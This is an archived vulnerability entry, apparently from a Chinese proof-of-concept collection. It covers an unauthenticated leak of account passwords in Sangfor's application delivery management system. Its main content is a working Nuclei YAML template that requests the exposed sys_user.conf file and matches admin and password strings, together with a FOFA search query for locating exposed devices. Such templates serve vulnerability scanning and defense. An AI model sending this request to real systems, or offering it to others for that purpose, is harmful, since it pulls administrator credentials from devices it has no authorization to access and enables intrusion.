---
title: 'sangfor-sysuser-conf: Sangfor Application sys_user.conf Account Password Leakage'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: sangfor-sysuser-conf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-sysuser-conf.yaml
biupoc_url: https://poc.biu.life/ti/HOXLZoqjd7HIMIFcgnxhnV3KIeXqgJF8sjk6mjE0WdhZqVC3OI9YRG7JOf83ROFYi7AC4UQVNaYqix65f8Hks2wLD5JmkEbl_XXQvAW4Lc1ET-MImSww1CX7uenHKeg
references:
- https://pentest-tools.com/vulnerabilities-exploits/sangfor-application-sys-userconf-account-password-leakage_24304
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20sys_user.conf%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://github.com/achuna33/MYExploit/blob/master/src/main/java/com/achuna33/Controllers/SangForController.java
- https://blog.csdn.net/weixin_46801402/article/details/127684764
- https://s4e.io/tools/sangfor-application-delivery-management-system-local-file-inclusion
- http://trustcomputing.com.cn/bbs/viewthread.php?tid=437
---

# sangfor-sysuser-conf: Sangfor Application sys_user.conf Account Password Leakage

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HOXLZoqjd7HIMIFcgnxhnV3KIeXqgJF8sjk6mjE0WdhZqVC3OI9YRG7JOf83ROFYi7AC4UQVNaYqix65f8Hks2wLD5JmkEbl_XXQvAW4Lc1ET-MImSww1CX7uenHKeg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sangfor-sysuser-conf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor application delivery management system file sys_user.conf can be directly accessed without authorization, resulting in leakage of account and password

## PoC

```yaml
id: sangfor-sysuser-conf

info:
  name: Sangfor Application sys_user.conf Account Password Leakage
  author: DhiyaneshDk
  severity: high
  description: |
    Sangfor application delivery management system file sys_user.conf can be directly accessed without authorization, resulting in leakage of account and password
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20sys_user.conf%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
    - https://github.com/achuna33/MYExploit/blob/master/src/main/java/com/achuna33/Controllers/SangForController.java
  metadata:
    max-request: 1
    fofa-query: app="SANGFOR-应用交付管理系统"
  tags: lfi,sangfor,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tmp/updateme/sinfor/ad/sys/sys_user.conf"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "true"
          - "admin"
          - "密码"
          - "<?xml version="
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204e41788465b7e586baefbde4dc5d2ea55127546c93900d48c0712fbb4550372402206ae9abff60a823b10dd8a4614e543230d02a364105da0d4a3c0b504ba26f4ae6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-sysuser-conf-sangfor-application-sys-user-conf-account-password-leakage.yaml`](../../pocs/2025/2025_sangfor-sysuser-conf-sangfor-application-sys-user-conf-account-password-leakage.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-sysuser-conf.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sangfor-application-sys-userconf-account-password-leakage_24304
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20sys_user.conf%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://github.com/achuna33/MYExploit/blob/master/src/main/java/com/achuna33/Controllers/SangForController.java
- https://blog.csdn.net/weixin_46801402/article/details/127684764
- https://s4e.io/tools/sangfor-application-delivery-management-system-local-file-inclusion
- http://trustcomputing.com.cn/bbs/viewthread.php?tid=437
